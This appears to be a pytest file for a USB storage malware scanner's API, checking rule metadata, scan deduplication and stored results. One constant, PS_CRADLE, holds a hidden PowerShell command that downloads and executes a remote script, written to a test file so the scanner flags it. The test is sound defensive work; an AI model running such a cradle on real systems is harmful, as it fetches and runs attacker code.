"""API contract for the storage-scanner endpoints (/storage/scan, /storage/results, /scanner/rules)."""

from __future__ import annotations

from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from usb_analyzer.api import main as api_main
from usb_analyzer.api.security import load_api_token

PS_CRADLE = b"powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')\""


def _headers() -> dict[str, str]:
    return {"X-API-Token": load_api_token(api_main.settings)}


def test_scanner_rules_exposes_c4_metadata_and_limits() -> None:
    client = TestClient(api_main.app)
    data = client.get("/api/v1/scanner/rules", headers=_headers()).json()
    assert data["rule_count"] == len(data["rules"])
    assert "usb_malware.yar" in data["namespaces"]
    for rule in data["rules"]:
        assert rule["confidence"] in ("low", "medium", "high")
        assert rule["severity"] in ("low", "medium", "high", "critical")
        assert {"namespace", "tags", "tactic", "description", "source"} <= set(rule)
    assert data["limits"]["window_bytes"] > data["limits"]["overlap_bytes"] > 0
    assert data["limits"]["analysis_limit"] >= 1


def test_storage_scan_aggregates_classification_and_dedupes_roots(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = TestClient(api_main.app)
    vol = tmp_path / "usb_vol"
    vol.mkdir()
    (vol / "run.ps1").write_bytes(PS_CRADLE)
    (vol / "notes.txt").write_text("hello")
    monkeypatch.setattr(
        api_main,
        "get_mounted_usb_volumes",
        lambda: [(r"USBSTOR\DISK\A", vol), (r"USBSTOR\DISK\B", vol)],  # same root, two IDs
    )
    data = client.post("/api/v1/storage/scan", json={}, headers=_headers()).json()
    assert data["volumes_scanned"] == 1
    assert data["classification"] == "suspicious"
    assert data["scan_complete"] is True
    assert data["cancelled"] is False
    result = data["results"][0]
    evil = next(f for f in result["file_analyses"] if f["path"] == "run.ps1")
    assert evil["absolute_path"] == str(vol / "run.ps1")
    assert evil["sha256"] and len(evil["sha256"]) == 64
    assert evil["coverage"]["complete"] is True

    rows = client.get("/api/v1/storage/results", headers=_headers()).json()["file_analyses"]
    stored = next(r for r in rows if r["path"] == "run.ps1" and r["scan_id"] == result.get("scan_id", r["scan_id"]))
    assert stored["classification"] == "suspicious"
    assert stored["coverage"]["complete"] is True
    assert stored["absolute_path"] == str(vol / "run.ps1")
    assert stored["sha256"] == evil["sha256"]
